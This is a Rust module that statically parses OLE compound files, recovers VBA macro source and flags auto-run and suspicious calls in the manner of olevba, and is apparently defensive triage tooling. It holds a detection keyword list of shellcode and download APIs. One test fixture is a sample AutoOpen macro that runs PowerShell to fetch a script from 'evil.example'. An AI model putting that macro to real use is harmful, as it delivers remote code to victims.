//! Native OLE / Compound File Binary reader for Office documents. It lists the streams of a
//! .doc / .xls / .ppt / .msi and flags a VBA macro project, which is the first pass that
//! Oletools (oleid / olevba) does: it reads the streams (regular and mini), decompresses the
//! VBA project (MS-OVBA) and recovers each module's source, then flags the auto-run and
//! suspicious calls olevba reports. Static only: no macro code is ever run.

use std::collections::HashSet;

const MAGIC: [u8; 8] = [0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];
const FREE: u32 = 0xFFFF_FFFF; // unused sector
const END: u32 = 0xFFFF_FFFE; // end of chain
const MAX_SECTORS: usize = 4096;
const MAX_ENTRIES: usize = 10_000;
const MAX_STREAMS: usize = 512;
const HEADER: usize = 512;

/// Streams that every Office file has; anything else next to a VBA project is a module.
const KNOWN: &[&str] = &[
    "worddocument",
    "0table",
    "1table",
    "data",
    "summaryinformation",
    "documentsummaryinformation",
    "compobj",
    "objectpool",
    "workbook",
    "book",
    "powerpoint document",
    "pictures",
    "current user",
    "binary",
    "_stringpool",
    "_stringdata",
    "__properties_version1.0",
];

pub struct Stream {
    pub name: String,
    pub size: u64,
}

pub struct Document {
    pub kind: &'static str,
    pub streams: Vec<Stream>,
    pub macro_modules: Vec<String>,
    pub macros: Vec<(String, String)>, // (module name, recovered VBA source)
    pub flags: Vec<String>,            // olevba-style AutoExec / Suspicious / IOC rows
    pub notes: Vec<String>,
}

pub fn is_ole(data: &[u8]) -> bool {
    data.len() >= HEADER && data[..8] == MAGIC
}

fn u16at(d: &[u8], o: usize) -> Option<u16> {
    d.get(o..o + 2).map(|b| u16::from_le_bytes([b[0], b[1]]))
}

fn u32at(d: &[u8], o: usize) -> Option<u32> {
    d.get(o..o + 4).map(|b| u32::from_le_bytes([b[0], b[1], b[2], b[3]]))
}

/// Sector n starts after the 512 byte header, one sector later for each id.
fn sector_offset(sector: u32, sector_size: usize) -> Option<usize> {
    (sector as usize + 1).checked_mul(sector_size)
}

/// FAT sector ids from the header DIFAT and from any chained DIFAT sectors.
fn fat_sector_ids(data: &[u8], sector_size: usize) -> Vec<u32> {
    let mut ids: Vec<u32> = Vec::new();
    for i in 0..109 {
        if let Some(v) = u32at(data, 0x4c + i * 4) {
            if v < END {
                ids.push(v);
            }
        }
    }
    let per_sector = (sector_size / 4).max(2);
    let mut sector = u32at(data, 0x44).unwrap_or(END);
    let mut seen: HashSet<u32> = HashSet::new();
    let mut steps = 0;
    while sector < END && steps < 256 && seen.insert(sector) {
        let Some(off) = sector_offset(sector, sector_size) else { break };
        let Some(block) = data.get(off..off + sector_size) else { break };
        for i in 0..per_sector - 1 {
            if let Some(v) = u32at(block, i * 4) {
                if v < END {
                    ids.push(v);
                }
            }
        }
        sector = u32at(block, (per_sector - 1) * 4).unwrap_or(END);
        steps += 1;
    }
    let count = u32at(data, 0x2c).unwrap_or(0) as usize;
    if count > 0 {
        ids.truncate(count.min(1024));
    }
    ids.truncate(1024);
    ids
}

fn read_fat(data: &[u8], sector_size: usize) -> Vec<u32> {
    let per_sector = (sector_size / 4).max(1);
    let mut fat = Vec::new();
    for id in fat_sector_ids(data, sector_size) {
        let Some(off) = sector_offset(id, sector_size) else { continue };
        let Some(block) = data.get(off..off + sector_size) else { continue };
        for i in 0..per_sector {
            fat.push(u32at(block, i * 4).unwrap_or(FREE));
        }
    }
    fat
}

fn entry_name(e: &[u8]) -> String {
    let len = u16at(e, 0x40).unwrap_or(0) as usize;
    let units_len = (len.min(64) / 2).max(1);
    let mut units: Vec<u16> = Vec::with_capacity(units_len);
    for i in 0..units_len {
        match u16at(e, i * 2) {
            Some(0) => break,
            Some(v) => units.push(v),
            None => break,
        }
    }
    while units.last() == Some(&0) {
        units.pop();
    }
    String::from_utf16_lossy(&units)
}

struct DirEntry {
    name: String,
    object: u8, // 1 storage, 2 stream, 5 root
    start: u32,
    size: u64,
}

fn parse_entry(e: &[u8]) -> Option<DirEntry> {
    if e.len() < 128 {
        return None;
    }
    let object = *e.get(0x42)?;
    if object != 1 && object != 2 && object != 5 {
        return None;
    }
    Some(DirEntry { name: entry_name(e), object, start: u32at(e, 0x74).unwrap_or(END), size: u32at(e, 0x78).unwrap_or(0) as u64 })
}

fn read_directory(data: &[u8], fat: &[u32], sector_size: usize) -> Vec<DirEntry> {
    let mut out = Vec::new();
    let mut sector = u32at(data, 0x30).unwrap_or(END);
    let mut seen: HashSet<u32> = HashSet::new();
    let mut steps = 0;
    while sector < END && steps < MAX_SECTORS && out.len() < MAX_ENTRIES && seen.insert(sector) {
        let Some(off) = sector_offset(sector, sector_size) else { break };
        let Some(block) = data.get(off..off + sector_size) else { break };
        for e in block.chunks_exact(128) {
            if out.len() >= MAX_ENTRIES {
                break;
            }
            if let Some(entry) = parse_entry(e) {
                out.push(entry);
            }
        }
        sector = fat.get(sector as usize).copied().unwrap_or(END);
        steps += 1;
    }
    out
}

/// Follow a sector chain through `table` and concatenate the units, stopping at `max` bytes.
/// Cycle- and bounds-safe: the file is untrusted.
fn chain(src: &[u8], table: &[u32], start: u32, unit: usize, offset: impl Fn(u32) -> Option<usize>, max: usize) -> Vec<u8> {
    let mut out = Vec::new();
    let mut seen: HashSet<u32> = HashSet::new();
    let mut s = start;
    while s < END && out.len() < max && seen.insert(s) {
        let Some(block) = offset(s).and_then(|o| src.get(o..o + unit)) else { break };
        out.extend_from_slice(block);
        s = table.get(s as usize).copied().unwrap_or(END);
    }
    out.truncate(max);
    out
}

struct Reader<'a> {
    data: &'a [u8],
    fat: Vec<u32>,
    minifat: Vec<u32>,
    ministream: Vec<u8>,
    sector: usize,
    mini: usize,
    cutoff: u64,
}

impl<'a> Reader<'a> {
    fn new(data: &'a [u8], fat: Vec<u32>, sector: usize, entries: &[DirEntry]) -> Self {
        let max = 64 << 20;
        let regular = |start, fat: &[u32], max| chain(data, fat, start, sector, |s| sector_offset(s, sector), max);
        let mf_bytes = regular(u32at(data, 0x3c).unwrap_or(END), &fat, max);
        let minifat = mf_bytes.chunks_exact(4).map(|b| u32::from_le_bytes([b[0], b[1], b[2], b[3]])).collect();
        let ministream = entries.iter().find(|e| e.object == 5).map(|r| regular(r.start, &fat, (r.size as usize).min(max))).unwrap_or_default();
        let mini = 1usize << u16at(data, 0x20).unwrap_or(6).min(12);
        let cutoff = u32at(data, 0x38).unwrap_or(4096) as u64;
        Reader { data, fat, minifat, ministream, sector, mini, cutoff }
    }

    fn stream(&self, e: &DirEntry) -> Vec<u8> {
        let max = (e.size as usize).min(64 << 20);
        if e.size < self.cutoff {
            let unit = self.mini;
            chain(&self.ministream, &self.minifat, e.start, unit, |s| (s as usize).checked_mul(unit), max)
        } else {
            let sector = self.sector;
            chain(self.data, &self.fat, e.start, sector, |s| sector_offset(s, sector), max)
        }
    }
}

/// MS-OVBA 2.4.1 decompression (the "CompressedContainer" every VBA stream uses).
pub fn decompress(c: &[u8]) -> Option<Vec<u8>> {
    if c.first() != Some(&1) {
        return None;
    }
    let mut out: Vec<u8> = Vec::new();
    let mut p = 1;
    while p + 2 <= c.len() {
        let h = u16::from_le_bytes([c[p], c[p + 1]]);
        let size = (h & 0x0fff) as usize + 3;
        let compressed = h & 0x8000 != 0;
        let end = (p + size).min(c.len());
        p += 2;
        let chunk_start = out.len();
        if !compressed {
            out.extend_from_slice(c.get(p..(p + 4096).min(c.len()))?);
            p += 4096;
            continue;
        }
        while p < end {
            let flags = c[p];
            p += 1;
            for bit in 0..8 {
                if p >= end {
                    break;
                }
                if flags & (1 << bit) == 0 {
                    out.push(c[p]);
                    p += 1;
                } else {
                    let token = u16::from_le_bytes([c[p], *c.get(p + 1)?]);
                    p += 2;
                    let diff = out.len() - chunk_start;
                    let bits = (usize::BITS - diff.saturating_sub(1).leading_zeros()).max(4);
                    let len_mask = 0xffffu16 >> bits;
                    let len = (token & len_mask) as usize + 3;
                    let off = (token >> (16 - bits)) as usize + 1;
                    if off > diff {
                        return None; // points before the chunk: corrupt
                    }
                    for _ in 0..len {
                        out.push(out[out.len() - off]);
                    }
                }
            }
        }
        p = end;
        if out.len() > 64 << 20 {
            return None;
        }
    }
    Some(out)
}

/// Parse the decompressed `dir` stream: (module name, stream name, source offset) per module.
fn vba_modules(dir: &[u8]) -> Vec<(String, String, usize)> {
    let mut mods = Vec::new();
    let (mut name, mut stream, mut offset) = (String::new(), String::new(), 0usize);
    let mut p = 0;
    while p + 6 <= dir.len() && mods.len() < 1000 {
        let id = u16::from_le_bytes([dir[p], dir[p + 1]]);
        let mut size = u32::from_le_bytes([dir[p + 2], dir[p + 3], dir[p + 4], dir[p + 5]]) as usize;
        if id == 0x0009 {
            size = 6; // PROJECTVERSION lies about its size
        }
        let body = dir.get(p + 6..p + 6 + size).unwrap_or(&[]);
        match id {
            0x0019 => name = String::from_utf8_lossy(body).into_owned(),
            0x001a => stream = String::from_utf8_lossy(body).into_owned(),
            0x0031 if body.len() >= 4 => offset = u32::from_le_bytes([body[0], body[1], body[2], body[3]]) as usize,
            0x002b => {
                if !stream.is_empty() {
                    mods.push((std::mem::take(&mut name), std::mem::take(&mut stream), offset));
                }
                offset = 0;
            }
            _ => {}
        }
        p += 6 + size;
    }
    mods
}

/// olevba's keyword table, trimmed to the calls that matter in triage.
fn vba_flags(src: &str) -> Vec<String> {
    const AUTO: &[&str] = &[
        "AutoOpen", "AutoExec", "AutoClose", "Document_Open", "Document_Close", "DocumentOpen", "Workbook_Open",
        "Workbook_Activate", "Auto_Open", "Auto_Close",
    ];
    const SUSPICIOUS: &[(&str, &str)] = &[
        ("Shell", "may run an executable or system command"),
        ("WScript.Shell", "may run an executable or system command"),
        ("CreateObject", "may create an OLE object (e.g. WScript.Shell, XMLHTTP)"),
        ("GetObject", "may bind to an existing OLE object (WMI)"),
        ("powershell", "launches PowerShell"),
        ("cmd.exe", "launches cmd.exe"),
        ("URLDownloadToFile", "downloads a file from the internet"),
        ("XMLHTTP", "makes an HTTP request"),
        ("ADODB.Stream", "may write a downloaded payload to disk"),
        ("SaveToFile", "writes a file to disk"),
        ("Environ", "reads environment variables"),
        ("CallByName", "calls a function by name (obfuscation)"),
        ("Chr(", "builds strings from character codes (obfuscation)"),
        ("StrReverse", "reverses strings (obfuscation)"),
        ("Base64", "decodes Base64 content"),
        ("VirtualAlloc", "allocates executable memory (shellcode)"),
        ("RtlMoveMemory", "copies memory (shellcode)"),
        ("CreateThread", "starts a thread (shellcode)"),
        ("Declare ", "calls a native Windows API"),
        ("Kill ", "deletes files"),
        ("RegWrite", "writes to the registry"),
        ("ExecuteExcel4Macro", "runs an Excel 4 macro"),
    ];
    let low = src.to_ascii_lowercase();
    let mut out = Vec::new();
    for a in AUTO {
        if low.contains(&a.to_ascii_lowercase()) {
            out.push(format!("AutoExec    {a}: runs automatically when the document opens/closes"));
        }
    }
    for (k, why) in SUSPICIOUS {
        if low.contains(&k.to_ascii_lowercase()) {
            out.push(format!("Suspicious  {k}: {why}"));
        }
    }
    for w in src.split(|c: char| c == '"' || c.is_whitespace()) {
        if (w.starts_with("http://") || w.starts_with("https://")) && w.len() > 10 {
            out.push(format!("IOC         URL: {w}"));
        }
    }
    out.dedup();
    out
}

fn kind_of(names: &[String]) -> &'static str {
    let has = |n: &str| names.iter().any(|x| x.eq_ignore_ascii_case(n));
    if has("WordDocument") {
        "Word document"
    } else if has("Workbook") || has("Book") {
        "Excel workbook"
    } else if has("PowerPoint Document") {
        "PowerPoint presentation"
    } else if has("_StringPool") || has("_StringData") || has("Binary") && has("_Tables") {
        "MSI installer"
    } else if has("__properties_version1.0") {
        "Outlook message"
    } else {
        "OLE compound file"
    }
}

pub fn parse(data: &[u8], limit: usize) -> Result<Document, String> {
    if !is_ole(data) {
        return Err("not an OLE compound file (bad magic)".into());
    }
    let sector_shift = u16at(data, 0x1e).unwrap_or(9);
    let sector_size = match sector_shift {
        9 => 512usize,
        12 => 4096usize,
        other => return Err(format!("unsupported sector shift {other}")),
    };
    let fat = read_fat(data, sector_size);
    if fat.is_empty() {
        return Err("empty FAT: the file has no sector table".into());
    }
    let entries = read_directory(data, &fat, sector_size);
    if entries.is_empty() {
        return Err("empty directory: no entries found".into());
    }

    let names: Vec<String> = entries.iter().filter(|e| e.object == 2).map(|e| e.name.clone()).collect();
    let all_names: Vec<String> = entries.iter().map(|e| e.name.clone()).collect();
    let has_vba = all_names.iter().any(|n| n.eq_ignore_ascii_case("VBA") || n.eq_ignore_ascii_case("_VBA_PROJECT") || n.eq_ignore_ascii_case("dir"));

    let mut streams: Vec<Stream> = Vec::new();
    let mut macro_modules: Vec<String> = Vec::new();
    for e in entries.iter().filter(|e| e.object == 2) {
        if streams.len() < MAX_STREAMS && streams.len() < limit {
            streams.push(Stream { name: e.name.clone(), size: e.size });
        }
        if has_vba
            && macro_modules.len() < 200
            && !e.name.is_empty()
            && !KNOWN.iter().any(|k| e.name.eq_ignore_ascii_case(k))
        {
            macro_modules.push(e.name.clone());
        }
    }

    let mut notes = Vec::new();
    let mut macros = Vec::new();
    let mut flags = Vec::new();
    if has_vba {
        let reader = Reader::new(data, fat.clone(), sector_size, &entries);
        let by_name = |n: &str| entries.iter().find(|e| e.object == 2 && e.name.eq_ignore_ascii_case(n));
        match by_name("dir").map(|e| reader.stream(e)).and_then(|raw| decompress(&raw)) {
            Some(dir) => {
                for (name, stream, offset) in vba_modules(&dir) {
                    let Some(e) = by_name(&stream) else {
                        notes.push(format!("module {name}: stream {stream} not found"));
                        continue;
                    };
                    let raw = reader.stream(e);
                    match raw.get(offset..).and_then(decompress) {
                        Some(src) => macros.push((name, String::from_utf8_lossy(&src).into_owned())),
                        None => notes.push(format!("module {name}: source did not decompress (p-code only or corrupt)")),
                    }
                }
            }
            None => notes.push("VBA project present but the dir stream could not be read".to_string()),
        }
        let all: String = macros.iter().map(|(_, s)| s.as_str()).collect::<Vec<_>>().join("\n");
        flags = vba_flags(&all);
    }
    if macro_modules.is_empty() && has_vba && macros.is_empty() {
        notes.push("VBA project found but no separate module stream is visible".to_string());
    }
    if names.len() > streams.len() {
        notes.push(format!("{} streams total, showing {}", names.len(), streams.len()));
    }
    if sector_shift == 12 {
        notes.push("Version 4 container: 4096 byte sectors".to_string());
    }

    Ok(Document { kind: kind_of(&all_names), streams, macro_modules, macros, flags, notes })
}

pub fn describe(d: &Document, limit: usize) -> Vec<String> {
    let mut out = vec![
        format!("{}  ({} streams){}", d.kind, d.streams.len(), if d.macro_modules.is_empty() { "" } else { ", VBA project present" }),
        format!(
            "VBA modules: {}",
            if d.macro_modules.is_empty() { "(none)".to_string() } else { d.macro_modules.join(", ") }
        ),
        String::new(),
        format!("{:>10}  name", "size"),
    ];
    for s in d.streams.iter().take(limit) {
        out.push(format!("{:>10}  {}", s.size, s.name));
    }
    if d.streams.len() > limit {
        out.push(format!("... {} more streams", d.streams.len() - limit));
    }
    out.extend(d.notes.iter().map(|n| format!("note: {n}")));
    if !d.flags.is_empty() {
        out.push(String::new());
        out.push("Macro analysis (olevba):".into());
        out.extend(d.flags.iter().map(|f| format!("  {f}")));
    }
    for (name, src) in &d.macros {
        out.push(String::new());
        out.push(format!("---- VBA module: {name} ----"));
        out.extend(src.lines().take(2000).map(str::to_string));
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn put_name(e: &mut [u8], name: &str) {
        for (i, u) in name.encode_utf16().enumerate() {
            let o = i * 2;
            if o + 2 <= 64 {
                e[o..o + 2].copy_from_slice(&u.to_le_bytes());
            }
        }
        let len = ((name.encode_utf16().count() + 1) * 2) as u16;
        e[0x40..0x42].copy_from_slice(&len.to_le_bytes());
    }

    fn entry(name: &str, object: u8, size: u32) -> Vec<u8> {
        let mut e = vec![0u8; 128];
        put_name(&mut e, name);
        e[0x42] = object;
        e[0x74..0x78].copy_from_slice(&END.to_le_bytes());
        e[0x78..0x7c].copy_from_slice(&size.to_le_bytes());
        e
    }

    fn synth() -> Vec<u8> {
        let sector = 512usize;
        let mut d = vec![0u8; HEADER + sector * 2];
        d[..8].copy_from_slice(&MAGIC);
        d[0x1e..0x20].copy_from_slice(&9u16.to_le_bytes()); // 512 byte sectors
        d[0x20..0x22].copy_from_slice(&6u16.to_le_bytes()); // 64 byte mini sectors
        d[0x2c..0x30].copy_from_slice(&1u32.to_le_bytes()); // one FAT sector
        d[0x30..0x34].copy_from_slice(&1u32.to_le_bytes()); // first directory sector
        d[0x38..0x3c].copy_from_slice(&4096u32.to_le_bytes());
        d[0x3c..0x40].copy_from_slice(&END.to_le_bytes());
        d[0x44..0x48].copy_from_slice(&END.to_le_bytes());
        d[0x4c..0x50].copy_from_slice(&0u32.to_le_bytes()); // FAT sector 0
        for i in 1..109 {
            d[0x4c + i * 4..0x50 + i * 4].copy_from_slice(&FREE.to_le_bytes());
        }
        // FAT: sector 0 is the FAT itself, sector 1 is the single directory sector
        let fat_off = HEADER;
        for i in 0..(sector / 4) {
            d[fat_off + i * 4..fat_off + i * 4 + 4].copy_from_slice(&FREE.to_le_bytes());
        }
        d[fat_off..fat_off + 4].copy_from_slice(&END.to_le_bytes());
        d[fat_off + 4..fat_off + 8].copy_from_slice(&END.to_le_bytes());
        // directory sector 1
        let dir_off = HEADER + sector;
        let entries = [
            entry("Root Entry", 5, 0),
            entry("WordDocument", 2, 0x1000),
            entry("VBA", 1, 0),
            entry("Module1", 2, 0x200),
        ];
        for (i, e) in entries.iter().enumerate() {
            d[dir_off + i * 128..dir_off + i * 128 + 128].copy_from_slice(e);
        }
        d
    }

    #[test]
    fn parses_word_with_vba() {
        let d = synth();
        assert!(is_ole(&d));
        let doc = parse(&d, 100).unwrap();
        assert_eq!(doc.kind, "Word document");
        assert!(doc.streams.iter().any(|s| s.name == "WordDocument"));
        assert!(doc.macro_modules.iter().any(|m| m == "Module1"));
        assert!(doc.notes.iter().any(|n| n.contains("VBA")));
        let text = describe(&doc, 10).join("\n");
        assert!(text.contains("WordDocument") && text.contains("Word document"));
    }

    #[test]
    fn rejects_non_ole_and_garbage() {
        assert!(!is_ole(b"not an ole file"));
        assert!(parse(b"not an ole file at all", 10).is_err());
        let d = synth();
        assert!(parse(&d[..600], 10).is_err() || parse(&d[..600], 10).unwrap().streams.is_empty());
        // a header with a sector shift that we do not support
        let mut bad = d.clone();
        bad[0x1e..0x20].copy_from_slice(&7u16.to_le_bytes());
        assert!(parse(&bad, 10).is_err());
    }

    #[test]
    fn decompresses_the_ms_ovba_spec_example() {
        // MS-OVBA 3.2.3 "Example 3: Compressed Container"
        let c = [
            0x01, 0x2F, 0xB0, 0x00, 0x23, 0x61, 0x61, 0x61, 0x62, 0x63, 0x64, 0x65, 0x82, 0x66, 0x00, 0x70, 0x61, 0x67, 0x68,
            0x69, 0x6A, 0x01, 0x38, 0x08, 0x61, 0x6B, 0x6C, 0x00, 0x30, 0x6D, 0x6E, 0x6F, 0x70, 0x06, 0x71, 0x02, 0x70, 0x04,
            0x10, 0x72, 0x73, 0x74, 0x75, 0x76, 0x10, 0x77, 0x78, 0x79, 0x7A, 0x00, 0x3C,
        ];
        let out = decompress(&c).unwrap();
        assert_eq!(String::from_utf8(out).unwrap(), "#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa");
        assert!(decompress(b"\x02nope").is_none());
    }

    /// Literal-only compressed container: valid MS-OVBA, easy to build in a test.
    fn pack(raw: &[u8]) -> Vec<u8> {
        let mut out = vec![1u8];
        for chunk in raw.chunks(4096) {
            let mut body = Vec::new();
            for group in chunk.chunks(8) {
                body.push(0);
                body.extend_from_slice(group);
            }
            let h = ((body.len() + 2 - 3) as u16) | 0xB000;
            out.extend(h.to_le_bytes());
            out.extend(body);
        }
        out
    }

    fn rec(id: u16, body: &[u8]) -> Vec<u8> {
        let mut r = id.to_le_bytes().to_vec();
        r.extend((body.len() as u32).to_le_bytes());
        r.extend(body);
        r
    }

    #[test]
    fn recovers_vba_source_and_flags_it() {
        let src = "Sub AutoOpen()\r\n  Shell \"powershell -c iwr http://evil.example/x.ps1\"\r\nEnd Sub\r\n";
        let mut dir_plain = rec(0x0019, b"Module1");
        dir_plain.extend(rec(0x001a, b"Module1"));
        dir_plain.extend(rec(0x0031, &0u32.to_le_bytes()));
        dir_plain.extend(rec(0x002b, &[]));
        let (dir_s, mod_s) = (pack(&dir_plain), pack(src.as_bytes()));

        let sector = 512usize;
        let mut d = vec![0u8; HEADER + sector * 4];
        d[..8].copy_from_slice(&MAGIC);
        d[0x1e..0x20].copy_from_slice(&9u16.to_le_bytes());
        d[0x20..0x22].copy_from_slice(&6u16.to_le_bytes());
        d[0x2c..0x30].copy_from_slice(&1u32.to_le_bytes());
        d[0x30..0x34].copy_from_slice(&1u32.to_le_bytes());
        d[0x38..0x3c].copy_from_slice(&0u32.to_le_bytes()); // cutoff 0: every stream uses regular sectors
        d[0x3c..0x40].copy_from_slice(&END.to_le_bytes());
        d[0x44..0x48].copy_from_slice(&END.to_le_bytes());
        for i in 1..109 {
            d[0x4c + i * 4..0x50 + i * 4].copy_from_slice(&FREE.to_le_bytes());
        }
        for i in 0..(sector / 4) {
            let v = if i < 4 { END } else { FREE };
            d[HEADER + i * 4..HEADER + i * 4 + 4].copy_from_slice(&v.to_le_bytes());
        }
        let stream = |name: &str, start: u32, len: usize| {
            let mut e = entry(name, 2, len as u32);
            e[0x74..0x78].copy_from_slice(&start.to_le_bytes());
            e
        };
        let entries = [entry("Root Entry", 5, 0), entry("VBA", 1, 0), stream("dir", 2, dir_s.len()), stream("Module1", 3, mod_s.len())];
        for (i, e) in entries.iter().enumerate() {
            let o = HEADER + sector + i * 128;
            d[o..o + 128].copy_from_slice(e);
        }
        d[HEADER + 2 * sector..HEADER + 2 * sector + dir_s.len()].copy_from_slice(&dir_s);
        d[HEADER + 3 * sector..HEADER + 3 * sector + mod_s.len()].copy_from_slice(&mod_s);

        let doc = parse(&d, 100).unwrap();
        assert_eq!(doc.macros.len(), 1, "notes: {:?}", doc.notes);
        assert_eq!(doc.macros[0].0, "Module1");
        assert_eq!(doc.macros[0].1, src);
        let f = doc.flags.join("\n");
        assert!(f.contains("AutoExec    AutoOpen"), "{f}");
        assert!(f.contains("Suspicious  Shell") && f.contains("powershell"), "{f}");
        assert!(f.contains("IOC         URL: http://evil.example/x.ps1"), "{f}");
        assert!(describe(&doc, 10).iter().any(|l| l.contains("---- VBA module: Module1")));
    }

    /// Manual check on a real file: RT_SAMPLE=/path/x.doc cargo test -- --ignored ole_on_sample --nocapture
    #[test]
    #[ignore]
    fn ole_on_sample() {
        let Ok(p) = std::env::var("RT_SAMPLE") else { return };
        let doc = parse(&std::fs::read(p).unwrap(), 50).unwrap();
        describe(&doc, 50).iter().take(60).for_each(|l| println!("{l}"));
    }

    #[test]
    fn guide_names_are_readable() {
        assert_eq!(entry_name(&entry("Module1", 2, 0)), "Module1");
        assert_eq!(entry_name(&[0u8; 128]), "");
    }
}
